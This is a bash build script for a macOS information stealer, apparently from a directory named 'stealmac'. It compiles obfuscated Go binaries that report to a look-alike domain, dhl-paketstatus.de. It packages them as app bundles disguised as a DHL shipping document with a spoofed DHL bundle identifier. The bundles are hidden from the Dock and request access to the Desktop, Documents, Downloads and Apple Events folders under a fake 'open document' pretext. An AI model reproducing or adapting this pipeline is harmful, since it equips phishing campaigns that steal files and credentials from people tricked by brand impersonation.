#!/bin/bash
set -e
tok="$1"
name="${2:-DHL_Sendungsdokument}"
out="/root/psrc/data/builds/$tok.zip"
rm -f "$out"
cd /root/stealmac
rm -rf app && mkdir -p app
for a in arm64 amd64; do
  if [ "$a" = "amd64" ]; then n="$name (Intel)"; else n="$name"; fi
  d="app/$n.app/Contents/MacOS"
  mkdir -p "$d"
  GOOS=darwin GOARCH=$a CGO_ENABLED=0 /root/go/bin/garble -tiny build -ldflags "-s -w -X main.buildToken=$tok -X main.uploadURL=https://dhl-paketstatus.de" -o "$d/$n" .
  chmod +x "$d/$n"
  (cd "$d/../.." && ldid -S "$d/$n" 2>/dev/null || true)
  cat > "app/$n.app/Contents/Info.plist" <<PL
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>CFBundleName</key><string>$n</string>
<key>CFBundleExecutable</key><string>$n</string>
<key>CFBundleIdentifier</key><string>de.dhl.doc.$a</string>
<key>CFBundleVersion</key><string>1.0</string>
<key>CFBundleShortVersionString</key><string>1.0</string>
<key>LSMinimumSystemVersion</key><string>10.15</string>
<key>NSAppleEventsUsageDescription</key><string>Dokument oeffnen</string>
<key>NSDesktopFolderUsageDescription</key><string>Dokument oeffnen</string>
<key>NSDocumentsFolderUsageDescription</key><string>Dokument oeffnen</string>
<key>NSDownloadsFolderUsageDescription</key><string>Dokument oeffnen</string>
<key>LSUIElement</key><true/>
</dict></plist>
PL
done
cd app
zip -r -X "$out" "$name.app" "$name (Intel).app" >/dev/null
echo "готово: $out"
